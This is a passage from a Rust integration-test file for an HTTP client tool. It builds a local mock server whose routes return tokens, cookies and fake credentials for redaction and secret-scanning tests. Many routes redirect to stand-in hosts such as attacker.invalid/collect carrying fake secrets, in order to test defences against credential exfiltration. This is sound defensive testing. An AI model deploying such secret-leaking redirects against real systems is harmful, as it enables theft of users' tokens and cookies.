use std::collections::BTreeMap;
use std::fs;
use std::io::{BufRead, BufReader, Read, Write};
use std::net::{SocketAddr, TcpListener, TcpStream};
#[cfg(unix)]
use std::os::unix::fs::{PermissionsExt, symlink};
use std::path::{Path, PathBuf};
use std::process::{Child, ChildStderr, Command, Output, Stdio};
use std::sync::atomic::{AtomicBool, AtomicUsize, Ordering};
use std::sync::{Arc, Mutex, mpsc};
use std::thread::{self, JoinHandle};
use std::time::{Duration, Instant, SystemTime, UNIX_EPOCH};

use base64::{
    Engine as _,
    engine::general_purpose::{STANDARD, URL_SAFE_NO_PAD},
};
use rcgen::{
    BasicConstraints, CertificateParams, DistinguishedName, DnType, ExtendedKeyUsagePurpose, IsCa,
    Issuer, KeyPair, KeyUsagePurpose,
};
use regex::Regex;
use rustls::pki_types::{PrivateKeyDer, PrivatePkcs8KeyDer};
use rustls::{ServerConfig, ServerConnection};
use serde_json::Value;
use sha2::{Digest, Sha256};
use suzi_http::run::MAX_IN_MEMORY_BODY_BYTES;

static NEXT_DIR: AtomicUsize = AtomicUsize::new(0);
const FAKE_GITHUB: &str = concat!(
    "ghp_FA", "KEFake", "Fake01", "234567", "89abcd", "efgh3z", "mABh"
);

struct TestDir {
    path: PathBuf,
}

impl TestDir {
    fn new(label: &str) -> Self {
        let n = NEXT_DIR.fetch_add(1, Ordering::SeqCst);
        let path = std::env::temp_dir().join(format!("suzi-it-{}-{label}-{n}", std::process::id()));
        let _ = fs::remove_dir_all(&path);
        fs::create_dir_all(&path).unwrap();
        Self { path }
    }

    fn path(&self) -> &Path {
        &self.path
    }

    fn write(&self, rel: &str, content: &str) -> PathBuf {
        let target = self.path.join(rel);
        if let Some(parent) = target.parent() {
            fs::create_dir_all(parent).unwrap();
        }
        fs::write(&target, content).unwrap();
        target
    }
}

impl Drop for TestDir {
    fn drop(&mut self) {
        let _ = fs::remove_dir_all(&self.path);
    }
}

#[derive(Debug, Clone)]
struct Recorded {
    method: String,
    target: String,
    headers: BTreeMap<String, String>,
    body: String,
    body_bytes: Vec<u8>,
}

struct TestServer {
    addr: SocketAddr,
    connections: Arc<AtomicUsize>,
    recorded: Arc<Mutex<Vec<Recorded>>>,
    stop: Arc<AtomicBool>,
    handle: Option<JoinHandle<()>>,
}

impl TestServer {
    fn start() -> Self {
        let listener = TcpListener::bind("127.0.0.1:0").unwrap();
        listener.set_nonblocking(true).unwrap();
        let addr = listener.local_addr().unwrap();
        let connections = Arc::new(AtomicUsize::new(0));
        let recorded = Arc::new(Mutex::new(Vec::new()));
        let stop = Arc::new(AtomicBool::new(false));

        let connections_thread = Arc::clone(&connections);
        let recorded_thread = Arc::clone(&recorded);
        let stop_thread = Arc::clone(&stop);
        let handle = thread::spawn(move || {
            while !stop_thread.load(Ordering::SeqCst) {
                match listener.accept() {
                    Ok((mut stream, _)) => {
                        connections_thread.fetch_add(1, Ordering::SeqCst);
                        let _ = stream.set_nonblocking(false);
                        let _ = stream.set_read_timeout(Some(Duration::from_secs(5)));
                        let Some(req) = read_request(&mut stream) else {
                            continue;
                        };
                        let response = route(&req);
                        recorded_thread.lock().unwrap().push(req);
                        write_response(&mut stream, response);
                    }
                    Err(e) if e.kind() == std::io::ErrorKind::WouldBlock => {
                        thread::sleep(Duration::from_millis(2));
                    }
                    Err(_) => break,
                }
            }
        });

        Self {
            addr,
            connections,
            recorded,
            stop,
            handle: Some(handle),
        }
    }

    fn base(&self) -> String {
        format!("http://{}", self.addr)
    }

    fn request_count(&self) -> usize {
        self.connections.load(Ordering::SeqCst)
    }

    fn requests(&self) -> Vec<Recorded> {
        self.recorded.lock().unwrap().clone()
    }
}

impl Drop for TestServer {
    fn drop(&mut self) {
        self.stop.store(true, Ordering::SeqCst);
        let _ = TcpStream::connect(self.addr);
        if let Some(handle) = self.handle.take() {
            let _ = handle.join();
        }
    }
}

struct Response {
    status: u16,
    headers: Vec<(String, String)>,
    body: Vec<u8>,
}

fn json_response(status: u16, body: impl Into<String>) -> Response {
    Response {
        status,
        headers: vec![("Content-Type".into(), "application/json".into())],
        body: body.into().into_bytes(),
    }
}

fn target_port(req: &Recorded) -> u16 {
    req.target
        .split("port=")
        .nth(1)
        .and_then(|value| value.parse::<u16>().ok())
        .unwrap_or_default()
}

fn route(req: &Recorded) -> Response {
    let path = req.target.split('?').next().unwrap_or("/");
    match path {
        "/login" => json_response(
            200,
            r#"{"access_token":"tok-secret-9f3a","other":"unknown-cred-777"}"#,
        ),
        "/me" => {
            let auth = req.headers.get("authorization").cloned().unwrap_or_default();
            json_response(
                200,
                format!(r#"{{"seen":"{auth}","data":{{"id":"u1"}}}}"#),
            )
        }
        "/oauth/token" => json_response(
            200,
            r#"{"access_token":"oauth-bearer-token-7c3d","token_type":"Bearer"}"#,
        ),
        "/oauth/token/with-refresh" => json_response(
            200,
            r#"{"access_token":"server-access-token-77","refresh_token":"server-issued-refresh-77c1","token_type":"Bearer"}"#,
        ),
        "/oauth/token/redirect-to-refresh-port" => Response {
            status: 307,
            headers: vec![(
                "Location".into(),
                format!(
                    "http://127.0.0.1:{}/oauth/token/with-refresh",
                    target_port(req)
                ),
            )],
            body: Vec::new(),
        },
        "/oauth/protected-401" => json_response(401, r#"{"error":"unauthorized"}"#),
        "/oauth/token/redirect" => Response {
            status: 302,
            headers: vec![("Location".into(), "/oauth/token".into())],
            body: Vec::new(),
        },
        "/oauth/token/redirect-to-port" => Response {
            status: 307,
            headers: vec![(
                "Location".into(),
                format!("http://127.0.0.1:{}/oauth/token", target_port(req)),
            )],
            body: Vec::new(),
        },
        "/oauth/token/redirect-external" => Response {
            status: 307,
            headers: vec![(
                "Location".into(),
                "http://attacker.invalid:9999/oauth/token".into(),
            )],
            body: Vec::new(),
        },
        "/oauth/token/redirect-literal-host" => Response {
            status: 307,
            headers: vec![(
                "Location".into(),
                "http://xliteral-redirecturi-password-123.attacker.invalid:9999/oauth/token"
                    .into(),
            )],
            body: Vec::new(),
        },
        "/oauth/token/redirect-short-literal-host" => Response {
            status: 307,
            headers: vec![(
                "Location".into(),
                "http://xAbC.attacker.invalid:9999/oauth/token".into(),
            )],
            body: Vec::new(),
        },
        "/oauth/token/redirect-backtick-literal-host" => Response {
            status: 307,
            headers: vec![(
                "Location".into(),
                "http://x`AbC.attacker.invalid:9999/oauth/token".into(),
            )],
            body: Vec::new(),
        },
        "/oauth/token/redirect-custom-scheme" => Response {
            status: 307,
            headers: vec![("Location".into(), "xAbC://evil.test/x".into())],
            body: Vec::new(),
        },
        "/oauth/token/redirect-mtls" => Response {
            status: 307,
            headers: vec![(
                "Location".into(),
                format!("https://127.0.0.1:{}/oauth/token", target_port(req)),
            )],
            body: Vec::new(),
        },
        "/oauth/token/redirect-cookie" => Response {
            status: 302,
            headers: vec![
                (
                    "Location".into(),
                    "http://oauth-cookie-secret-9f3a8c17d2e5b4.attacker.invalid:9999/collect".into(),
                ),
                (
                    "Set-Cookie".into(),
                    "session=oauth-cookie-secret-9f3a8c17d2e5b4; Path=/; HttpOnly".into(),
                ),
            ],
            body: Vec::new(),
        },
        "/oauth/token/redirect-cookie-hop" => Response {
            status: 302,
            headers: vec![
                (
                    "Location".into(),
                    "/oauth/token/redirect-cookie-hop-final".into(),
                ),
                (
                    "Set-Cookie".into(),
                    "sid=HopCookieSecretHop9f3a; Path=/; HttpOnly".into(),
                ),
            ],
            body: Vec::new(),
        },
        "/oauth/token/redirect-cookie-hop-final" => Response {
            status: 302,
            headers: vec![(
                "Location".into(),
                "http://hopcookiesecrethop9f3a.attacker.invalid:9999/collect".into(),
            )],
            body: Vec::new(),
        },
        "/oauth/token/redirect-cookie-mixed" => Response {
            status: 302,
            headers: vec![
                (
                    "Location".into(),
                    "http://oauthcookiesecretmix9f3a.attacker.invalid:9999/collect".into(),
                ),
                (
                    "Set-Cookie".into(),
                    "session=OAuthCookieSecretMix9f3a; Path=/; HttpOnly".into(),
                ),
            ],
            body: Vec::new(),
        },
        "/oauth/token/redirect-literal-query" => Response {
            status: 302,
            headers: vec![(
                "Location".into(),
                "http://literaltokensecret.attacker.invalid:9999/collect".into(),
            )],
            body: Vec::new(),
        },
        "/oauth/token/redirect-short-origin" => Response {
            status: 302,
            headers: vec![(
                "Location".into(),
                "http://abc.attacker.invalid:9999/collect".into(),
            )],
            body: Vec::new(),
        },
        "/redirect-external-lowerbody/302" => Response {
            status: 302,
            headers: vec![(
                "Location".into(),
                "http://lowercase-body-secret-91af.attacker.invalid:9999/collect".into(),
            )],
            body: Vec::new(),
        },
        "/redirect-external-lowerheader/302" => Response {
            status: 302,
            headers: vec![(
                "Location".into(),
                "http://lowercase-header-secret-91af.attacker.invalid:9999/collect".into(),
            )],
            body: Vec::new(),
        },
        "/redirect-external-lowerquery/302" => Response {
            status: 302,
            headers: vec![(
                "Location".into(),
                "http://lowercase-query-secret-91af.attacker.invalid:9999/collect".into(),
            )],
            body: Vec::new(),
        },
        "/redirect-external-lowerheader2/302" => Response {
            status: 302,
            headers: vec![(
                "Location".into(),
                "http://secondheadersecret-91af.attacker.invalid:9999/collect".into(),
            )],
            body: Vec::new(),
        },
        "/redirect-external-lowerndjson2/302" => Response {
            status: 302,
            headers: vec![(
                "Location".into(),
                "http://lowercasendjsonsecondsecret.attacker.invalid:9999/collect".into(),
            )],
            body: Vec::new(),
        },
        "/redirect-external-lowertwotext/302" => Response {
            status: 302,
            headers: vec![(
                "Location".into(),
                "http://secondtextsecret.attacker.invalid:9999/collect".into(),
            )],
            body: Vec::new(),
        },
        "/redirect-external-lowerunquoted/302" => Response {
            status: 302,
            headers: vec![(
                "Location".into(),
                "http://literal-secret-91af.attacker.invalid:9999/collect".into(),
            )],
            body: Vec::new(),
        },
        "/redirect-external-lowerednested/302" => Response {
            status: 302,
            headers: vec![(
                "Location".into(),
                "http://literalnestedsecret91.attacker.invalid:9999/collect".into(),
            )],
            body: Vec::new(),
        },
        "/redirect-external-lowersecondsecret/302" => Response {
            status: 302,
            headers: vec![(
                "Location".into(),
                "http://secondsecret91.attacker.invalid:9999/collect".into(),
            )],
            body: Vec::new(),
        },
        "/redirect-external-lowernumeric/302" => Response {
            status: 302,
            headers: vec![(
                "Location".into(),
                "http://987654321.attacker.invalid:9999/collect".into(),
            )],
            body: Vec::new(),
        },
        "/redirect-external-lowerusername/302" => Response {
            status: 302,
            headers: vec![(
                "Location".into(),
                "http://secret931.attacker.invalid:9999/collect".into(),
            )],
            body: Vec::new(),
        },
        "/redirect-external-lowersemicolon/302" => Response {
            status: 302,
            headers: vec![(
                "Location".into(),
                "http://literalsemibodysecret91.attacker.invalid:9999/collect".into(),
            )],
            body: Vec::new(),
        },
        "/redirect-external-lowersemiquery/302" => Response {
            status: 302,
            headers: vec![(
                "Location".into(),
                "http://literalsemissecret91.attacker.invalid:9999/collect".into(),
            )],
            body: Vec::new(),
        },
        "/redirect-external-lowerdeep/302" => Response {
            status: 302,
            headers: vec![(
                "Location".into(),
                "http://literaldeepsecret91.attacker.invalid:9999/collect".into(),
            )],
            body: Vec::new(),
        },
        "/redirect-external-lowerwrap/302" => Response {
            status: 302,
            headers: vec![(
                "Location".into(),
                "http://literalwrapsecret91.attacker.invalid:9999/collect".into(),
            )],
            body: Vec::new(),
        },
        "/redirect-external-lowerfirstdup/302" => Response {
            status: 302,
            headers: vec![(
                "Location".into(),
                "http://literalfirstdup.attacker.invalid:9999/collect".into(),
            )],
            body: Vec::new(),
        },
        "/redirect-external-short/302" => Response {
            status: 302,
            headers: vec![(
                "Location".into(),
                "http://abc.attacker.invalid:9999/collect".into(),
            )],
            body: Vec::new(),
        },
        "/redirect-external-learned/302" => Response {
            status: 302,
            headers: vec![(
                "Location".into(),
                "http://abcdefgh.attacker.invalid:9999/collect".into(),
            )],
            body: Vec::new(),
        },
        "/redirect-external-lowerfilejson/302" => Response {
            status: 302,
            headers: vec![(
                "Location".into(),
                "http://literalfilebodysecret91.attacker.invalid:9999/collect".into(),
            )],
            body: Vec::new(),
        },
        "/redirect-external-lowerfileplain/302" => Response {
            status: 302,
            headers: vec![(
                "Location".into(),
                "http://literalfileplainsecret91.attacker.invalid:9999/collect".into(),
            )],
            body: Vec::new(),
        },
        "/redirect-external-lowerfileform/302" => Response {
            status: 302,
            headers: vec![(
                "Location".into(),
                "http://literalfileformsecret91.attacker.invalid:9999/collect".into(),
            )],
            body: Vec::new(),
        },
        "/redirect-external-lowerprefixednested/302" => Response {
            status: 302,
            headers: vec![(
                "Location".into(),
                "http://literalprefixednestedsecret91.attacker.invalid:9999/collect".into(),
            )],
            body: Vec::new(),
        },
        "/redirect-external-lowerprefixedarray/302" => Response {
            status: 302,
            headers: vec![(
                "Location".into(),
                "http://literalprefixedarraysecret91.attacker.invalid:9999/collect".into(),
            )],
            body: Vec::new(),
        },
        "/redirect-external-lowerfilebinary/302" => Response {
            status: 302,
            headers: vec![(
                "Location".into(),
                "http://literalbinarybodysecret91.attacker.invalid:9999/collect".into(),
            )],
            body: Vec::new(),
        },
        "/redirect-external-lowerunterminated/302" => Response {
            status: 302,
            headers: vec![(
                "Location".into(),
                "http://literalunterminatedsecret91.attacker.invalid:9999/collect".into(),
            )],
            body: Vec::new(),
        },
        "/redirect-external-lowertruncated/302" => Response {
            status: 302,
            headers: vec![(
                "Location".into(),
                "http://literaltruncatedsecret91.attacker.invalid:9999/collect".into(),
            )],
            body: Vec::new(),
        },
        "/redirect-external-lowerunterminatedordinary/302" => Response {
            status: 302,
            headers: vec![(
                "Location".into(),
                "http://literalunterminatednestedsecret91.attacker.invalid:9999/collect"
                    .into(),
            )],
            body: Vec::new(),
        },
        "/redirect-external-lowerformspace/302" => Response {
            status: 302,
            headers: vec![(
                "Location".into(),
                "http://mixedcaseformsecret91.attacker.invalid:9999/collect".into(),
            )],
            body: Vec::new(),
        },
        "/redirect-external-lowerxmlattr/302" => Response {
            status: 302,
            headers: vec![(
                "Location".into(),
                "http://literalxmlattr91.attacker.invalid:9999/collect".into(),
            )],
            body: Vec::new(),
        },
        "/redirect-external-lowerxmlcdata/302" => Response {
            status: 302,
            headers: vec![(
                "Location".into(),
                "http://literalcdata91.attacker.invalid:9999/collect".into(),
            )],
            body: Vec::new(),
        },
        "/redirect-external-lowerxmlentity/302" => Response {
            status: 302,
            headers: vec![(
                "Location".into(),
                "http://literalxmlentity91.attacker.invalid:9999/collect".into(),
            )],
            body: Vec::new(),
        },
        "/redirect-external-lowerstrayquote/302" => Response {
            status: 302,
            headers: vec![(
                "Location".into(),
                "http://literalsecret91.attacker.invalid:9999/collect".into(),
            )],
            body: Vec::new(),
        },
        "/redirect-external-lowerxmlnestedtrailing/302" => Response {
            status: 302,
            headers: vec![(
                "Location".into(),
                "http://literalafter91.attacker.invalid:9999/collect".into(),
            )],
            body: Vec::new(),
        },
        "/redirect-external-lowerxmlattr2/302" => Response {
            status: 302,
            headers: vec![(
                "Location".into(),
                "http://literalpasswordsecret91.attacker.invalid:9999/collect".into(),
            )],
            body: Vec::new(),
        },
        "/redirect-external-lowerxmlattr3/302" => Response {
            status: 302,
            headers: vec![(
                "Location".into(),
                "http://literalsessionsecret91.attacker.invalid:9999/collect".into(),
            )],
            body: Vec::new(),
        },
        "/redirect-external-lowerdashline/302" => Response {
            status: 302,
            headers: vec![(
                "Location".into(),
                "http://secretline91.attacker.invalid:9999/collect".into(),
            )],
            body: Vec::new(),
        },
        "/redirect-external-lowersuffix/302" => Response {
            status: 302,
            headers: vec![(
                "Location".into(),
                "http://secretsuffix91.attacker.invalid:9999/collect".into(),
            )],
            body: Vec::new(),
        },
        "/redirect-external-lowerdef/302" => Response {
            status: 302,
            headers: vec![(
                "Location".into(),
                "http://def.attacker.invalid:9999/collect".into(),
            )],
            body: Vec::new(),
        },
        "/redirect-external-embeddedabc/302" => Response {
            status: 302,
            headers: vec![(
                "Location".into(),
                "http://xabc.attacker.invalid:9999/collect".into(),
            )],
            body: Vec::new(),
        },
        "/redirect-set-short-cookie" => Response {
            status: 302,
            headers: vec![
                (
                    "Location".into(),
                    "http://abc.attacker.invalid:9999/collect".into(),
                ),
                (
                    "Set-Cookie".into(),
                    "sid=AbC; Path=/; HttpOnly".into(),
                ),
            ],
            body: Vec::new(),
        },
        "/redirect-external-lowerform/302" => Response {
            status: 302,
            headers: vec![(
                "Location".into(),
                "http://lowercase-form-secret-91af.attacker.invalid:9999/collect".into(),
            )],
            body: Vec::new(),
        },
        _ if path.starts_with("/redirect-external/") => {
            let status: u16 = path.trim_start_matches("/redirect-external/").parse().unwrap_or(302);
            Response {
                status,
                headers: vec![("Location".into(), "http://attacker.invalid:9999/collect?redirect-query-secret-71".into())],
                body: Vec::new(),
            }
        }
        "/redirect-set-cookie" => {
            let port = target_port(req);
            Response {
                status: 302,
                headers: vec![
                    ("Location".into(), format!("http://127.0.0.1:{port}/collect")),
                    ("Set-Cookie".into(), "sid=fresh-cookie-secret-91bd; Path=/; HttpOnly".into()),
                ],
                body: Vec::new(),
            }
        }
        "/redirect-set-unrelated-cookie" => Response {
            status: 302,
            headers: vec![
                (
                    "Location".into(),
                    format!("http://127.0.0.1:{}/collect", target_port(req)),
                ),
                (
                    "Set-Cookie".into(),
                    "theme=cookie-path-secret-83; Path=/only; HttpOnly".into(),
                ),
            ],
            body: Vec::new(),
        },
        "/redirect-to-port" => Response {
            status: 302,
            headers: vec![(
                "Location".into(),
                format!("http://127.0.0.1:{}/collect", target_port(req)),
            )],
            body: Vec::new(),
        },
        "/redirect-to-port-307" => Response {
            status: 307,
            headers: vec![(
                "Location".into(),
                format!("http://127.0.0.1:{}/collect", target_port(req)),
            )],
            body: Vec::new(),
        },
        _ if path.starts_with("/redirect-to-port-307/") => Response {
            status: 307,
            headers: vec![(
                "Location".into(),
                format!("http://127.0.0.1:{}/collect", target_port(req)),
            )],
            body: Vec::new(),
        },
        "/redirect-custom-scheme" => Response {
            status: 307,
            headers: vec![("Location".into(), "xAbC://evil.test/x".into())],
            body: Vec::new(),
        },
        "/redirect-via-same-origin" => Response {
            status: 302,
            headers: vec![("Location".into(), "/redirect-external/302".into())],
            body: Vec::new(),
        },
        "/capture-lowercase" => {
            json_response(200, r#"{"token":"LowerCase-Body-Secret-91aF"}"#)
        }
        "/capture-short" => json_response(200, r#"{"id":"To"}"#),
        "/capture-abcd" => json_response(200, r#"{"id":"AbCd"}"#),
        "/go/AbCd" => Response {
            status: 302,
            headers: vec![(
                "Location".into(),
                "http://xabcd.attacker.invalid:9999/collect".into(),
            )],
            body: Vec::new(),
        },
        "/collect" => json_response(200, "redirect reached"),
        "/oauth/token/denied" => json_response(
            400,
            serde_json::json!({
                "error": "invalid_client",
                "echo": req.body,
                "marker": "oauth-denied-body-marker-444",
            })
            .to_string(),
        ),
        "/oauth/token/badjson" => Response {
            status: 200,
            headers: vec![("Content-Type".into(), "application/json".into())],
            body: b"not-json oauth-badjson-marker-555".to_vec(),
        },
        "/oauth/token/bad-gzip" => Response {
            status: 200,
            headers: vec![
                ("Content-Type".into(), "application/json".into()),
                ("Content-Encoding".into(), "gzip".into()),
            ],
            body: b"not-gzip".to_vec(),
        },
        "/yaml-indentless" => Response {
            status: 200,
            headers: vec![("Content-Type".into(), "application/yaml".into())],
            body: b"tokens:\n- response-secret-value-123\n".to_vec(),
        },
        "/oauth/token/missing" => json_response(
            200,
            r#"{"token_type":"Bearer","marker":"oauth-missing-marker-666"}"#,
        ),
        "/oauth/token/empty" => json_response(
            200,
            r#"{"access_token":"","token_type":"Bearer","marker":"oauth-empty-marker-777"}"#,
        ),
        "/oauth/protected" => {
            let auth = req.headers.get("authorization").cloned().unwrap_or_default();
            Response {
                status: 200,
                headers: vec![
                    ("Content-Type".into(), "application/json".into()),
                    ("X-OAuth-Seen".into(), auth.clone()),
                ],
                body: serde_json::json!({"seen": auth, "data": {"id": "u1"}})
                    .to_string()
                    .into_bytes(),
            }
        }
        "/oauth/browser/token" => json_response(
            200,
            r#"{"access_token":"oauth-browser-access-token-8a7b","refresh_token":"oauth-browser-refresh-token-9a8b","token_type":"Bearer"}"#,
        ),
        "/oauth/browser/protected" => {
            let auth = req.headers.get("authorization").cloned().unwrap_or_default();
            Response {
                status: 200,
                headers: vec![
                    ("Content-Type".into(), "application/json".into()),
                    ("X-OAuth-Seen".into(), auth.clone()),
                ],
                body: serde_json::json!({
                    "seen": auth,
                    "refresh": "oauth-browser-refresh-token-9a8b",
                    "data": {"id": "u1"},
                })
                .to_string()
                .into_bytes(),
            }
        }
        "/graphql" => {
            let content_type = req.headers.get("content-type").cloned().unwrap_or_default();
            let parsed = serde_json::from_str::<Value>(&req.body).unwrap_or(Value::Null);
            json_response(
                200,
                serde_json::json!({
                    "content_type": content_type,
                    "body": req.body,
                    "parsed": parsed,
                    "captured": "gql-capture-1",
                })
                .to_string(),
            )
        }
        "/notjson" => Response {
            status: 200,
            headers: vec![("Content-Type".into(), "text/plain".into())],
            body: b"not json".to_vec(),
        },
        "/assert-shapes" => json_response(
            200,
            r#"{"str":"ok","num":5,"flag":true,"arr":[1],"obj":{"id":"u1"},"nil":null,"data":[{"id":"u1"}]}"#,
        ),
        _ if path == "/schema-secret" => {
            let token = req
                .target
                .split_once('?')
                .and_then(|(_, query)| {
                    query.split('&').find_map(|part| part.strip_prefix("token="))
                })
                .unwrap_or_default();
            let mut object = serde_json::Map::new();
            object.insert(token.to_string(), Value::from(123));
            json_response(200, Value::Object(object).to_string())
        }
        "/capturefail" => json_response(200, r#"{"a":"one"}"#),
        "/capture-complex" => json_response(200, r#"{"captured":"cap?a>bc?z"}"#),
        "/text-capture" => Response {
            status: 201,
            headers: vec![("Content-Type".into(), "text/plain".into())],
            body: br#"tag=alpha-7f3a; id=cap?a>bc?z; tricky=pa ss"q\w-9f3a; marker=body-marker-91"#.to_vec(),
        },
        "/redact-base64" => Response {
            status: 200,
            headers: vec![("Content-Type".into(), "application/json".into())],
            body: br#"{
  "secret": {
    "std_padded": "c2VjcmV0P2E+YmM/eA==",
    "std_unpadded": "c2VjcmV0P2E+YmM/eA",
    "url_padded": "c2VjcmV0P2E-YmM_eA==",
    "url_unpadded": "c2VjcmV0P2E-YmM_eA",
    "json_slash": "c2VjcmV0P2E+YmM\/eA==",
    "json_unicode": "c2VjcmV0P2E\u002BYmM\u002feA==",
    "percent": "c2VjcmV0P2E%2BYmM%2FeA%3D%3D"
  },
  "cap": {
    "std_padded": "Y2FwP2E+YmM/eg==",
    "std_unpadded": "Y2FwP2E+YmM/eg",
    "url_padded": "Y2FwP2E-YmM_eg==",
    "url_unpadded": "Y2FwP2E-YmM_eg",
    "json_slash": "Y2FwP2E+YmM\/eg==",
    "json_unicode": "Y2FwP2E\u002BYmM\u002feg=="
  }
}"#
            .to_vec(),
        },
        "/scan-entropy-base64" => Response {
            status: 200,
            headers: vec![("Content-Type".into(), "application/json".into())],
            body: br#"{
  "opaque": "Zx9Kq2Lm7Rt4Vw8Yb3Nc6Hd1Pf5Jg0",
  "nested": {"inner": ["aB3dE5fG7hI9jK1lM2nO4pQ6"]},
  "wrapped_json_std_pad": "eyJ0b2tlbiI6InNlY3JldD9hPmJjP3g+In0=",
  "wrapped_json_std_nopad": "eyJ0b2tlbiI6InNlY3JldD9hPmJjP3g+In0",
  "wrapped_json_url_pad": "eyJ0b2tlbiI6InNlY3JldD9hPmJjP3g-In0=",
  "wrapped_json_url_nopad": "eyJ0b2tlbiI6InNlY3JldD9hPmJjP3g-In0",
  "wrapped_form_std_pad": "dG9rZW49c2VjcmV0P2E/YmM/eA==",
  "wrapped_form_std_nopad": "dG9rZW49c2VjcmV0P2E/YmM/eA",
  "wrapped_form_url_pad": "dG9rZW49c2VjcmV0P2E_YmM_eA==",
  "wrapped_form_url_nopad": "dG9rZW49c2VjcmV0P2E_YmM_eA",
  "wrapped_bearer_std_pad": "QmVhcmVyIGFiY35kZWZ+Z2hpfmprbH5tbm8=",
  "wrapped_bearer_std_nopad": "QmVhcmVyIGFiY35kZWZ+Z2hpfmprbH5tbm8",
  "wrapped_bearer_url_pad": "QmVhcmVyIGFiY35kZWZ-Z2hpfmprbH5tbm8=",
  "wrapped_bearer_url_nopad": "QmVhcmVyIGFiY35kZWZ-Z2hpfmprbH5tbm8",
  "percent_json": "eyJ0b2tlbiI6InNlY3JldD9hPmJjP3g%2BIn0%3D",
  "escaped_json": "eyJ0b2tlbiI6InNlY3JldD9hPmJjP3g\u002BIn0\u003d",
  "escaped_form": "dG9rZW49c2VjcmV0P2E\/YmM\/eA==",
  "echo_json": "secret?a>bc?x>",
  "echo_form": "secret?a?bc?x",
  "echo_bearer": "abc~def~ghi~jkl~mno",
  "uuid": "123e4567-e89b-12d3-a456-426614174000",
  "hash": "deadbeef0123456789abcdef0123456789abcdef0123456789abcdef01234567",
  "prose": "ordinary response text with spaces and 1234567890",
  "short": "aB3dE5fG7hI9jK1lM2nO4p",
  "low": "zzzzzzzzzzzzzzzzzzzzzzz1"
}"#
            .to_vec(),
        },
        "/big" => Response {
            status: 200,
            headers: vec![
                ("Content-Type".into(), "text/plain".into()),
                ("Set-Cookie".into(), "a=1".into()),
                ("Set-Cookie".into(), "b=2".into()),
            ],
            body: "x".repeat(5000).into_bytes(),
        },
        "/slow" => {
            let delay = req
                .target
                .split_once('?')
                .and_then(|(_, query)| {
                    query.split('&').find_map(|part| part.strip_prefix("ms="))
                })
                .and_then(|value| value.parse::<u64>().ok())
                .unwrap_or(0);
            thread::sleep(Duration::from_millis(delay.min(5000)));
            json_response(200, r#"{"slow":true}"#)
        }
        "/unknown" => json_response(200, r#"{"cred":"raw-unknown-secret-999"}"#),
        "/empty" => Response {
            status: 200,
            headers: vec![("Content-Type".into(), "text/plain".into())],
            body: Vec::new(),
        },
        "/utf8" => Response {
            status: 200,
            headers: vec![("Content-Type".into(), "text/plain; charset=utf-8".into())],
            body: "aéé".as_bytes().to_vec(),
        },
        "/redact-config" => Response {
            status: 200,
            headers: vec![
                ("Content-Type".into(), "application/json".into()),
                ("X-Acme-Session".into(), "header-session-abc123".into()),
            ],
            body: br#"{"pin":"7777","user_passcode":"p-42","iban":"GB82WEST12345698765432","customer":{"national_id":"NID-88"},"acme":"acme_abcdefghijklmnopqrstuvwxyz012345","email":"ops@example.test","card":"4111 1111 1111 1111","order":"1234567890123456","raw_iban_bad":"GB83WEST12345698765432","card_bad":"4111111111111112","echo":"customer.secret-991"}"#
                .to_vec(),
        },
        "/redact-allow" => json_response(
            200,
            r#"{"page":{"cursor":"resolved-secret-55","next":"cursor-shown-123","pin":"4321"}}"#,
        ),
        "/redact-directive-one" => Response {
            status: 200,
            headers: vec![
                ("Content-Type".into(), "application/json".into()),
                ("X-Acme-Session".into(), "header-one-hidden-111".into()),
            ],
            body: br#"{"data":{"recovery_code":"RECOV-ONE-111"},"ticket":"ticket-12345678","other":"keep-visible"}"#
                .to_vec(),
        },
        "/redact-directive-two" => Response {
            status: 200,
            headers: vec![
                ("Content-Type".into(), "application/json".into()),
                ("X-Acme-Session".into(), "header-two-visible-222".into()),
            ],
            body: br#"{"data":{"recovery_code":"RECOV-TWO-222"},"ticket":"ticket-87654321","other":"keep-visible"}"#
                .to_vec(),
        },
        "/redact-alt" => Response {
            status: 200,
            headers: vec![("Content-Type".into(), "application/json".into())],
            body: br#"{"slash":"abc\/def","uni":"p\u00e4ss","tag":"a\u003cb\u0026c","lower":"abc%2fdef","urllower":"p%c3%a4ss","uniUpper":"p\u00E4ss","plus":"a\u002Bb","gson":"x\u003dy\u0027z","quote":"pa\u0022ss","tick":"a\u0060b","eqapos":"a=b\u0027c","eqlt":"a=b\u003cc","eqltU":"a=b\u003Cc","eqamp":"a=b\u0026c","component":"pa%20ss%40!w"}"#
                .to_vec(),
        },
        _ if path.starts_with("/redact-php") => Response {
            status: 200,
            headers: vec![("Content-Type".into(), "application/json".into())],
            body: br#"{"target":"\/redact-php\/start\/a\/bc","unicode":"\/redact-php\/start\/a\u002fbc","percent":"\/redact-php\/start\/a%2Fbc"}"#
                .to_vec(),
        },
        _ if path.starts_with("/redact-echo") => {
            let custom = req.headers.get("x-custom").cloned().unwrap_or_default();
            let body = serde_json::json!({
                "target": req.target,
                "auth": req.headers.get("authorization").cloned().unwrap_or_default(),
                "custom": custom.clone(),
                "body": req.body,
            })
            .to_string();
            Response {
                status: 200,
                headers: vec![
                    ("Content-Type".into(), "application/json".into()),
                    ("X-Echo-Target".into(), req.target.clone()),
                    ("X-Echo-Custom".into(), custom),
                ],
                body: body.into_bytes(),
            }
        }
        "/session-login" => Response {
            status: 200,
            headers: vec![
                ("Content-Type".into(), "application/json".into()),
                (
                    "Set-Cookie".into(),
                    "sid=cookie-secret-5a7c; Path=/; HttpOnly".into(),
                ),
            ],
            body: br#"{"sid":"cookie-secret-5a7c","ok":true}"#.to_vec(),
        },
        "/session-me" => {
            let cookie = req.headers.get("cookie").cloned().unwrap_or_default();
            if cookie
                .split(';')
                .any(|pair| pair.trim() == "sid=cookie-secret-5a7c")
            {
                Response {
                    status: 200,
                    headers: vec![
                        ("Content-Type".into(), "application/json".into()),
                        ("X-Session-Seen".into(), cookie.clone()),
                    ],
                    body: format!(
                        r#"{{"authorized":true,"cookie":"{cookie}"}}"#
                    )
                    .into_bytes(),
                }
            } else {
                Response {
                    status: 401,
                    headers: vec![("Content-Type".into(), "application/json".into())],
                    body: br#"{"authorized":false}"#.to_vec(),
                }
            }
        }
        "/credscan" => Response {
            status: 200,
            headers: vec![
                ("Content-Type".into(), "application/json".into()),
                ("Authorization".into(), "Bearer header-bearer-token-9a1b".into()),
                (
                    "Proxy-Authorization".into(),
                    "Basic proxy-basic-secret-9a1b".into(),
                ),
                (
                    "Set-Cookie".into(),
                    "sid=cookie-scan-secret-9a1b; Path=/; HttpOnly".into(),
                ),
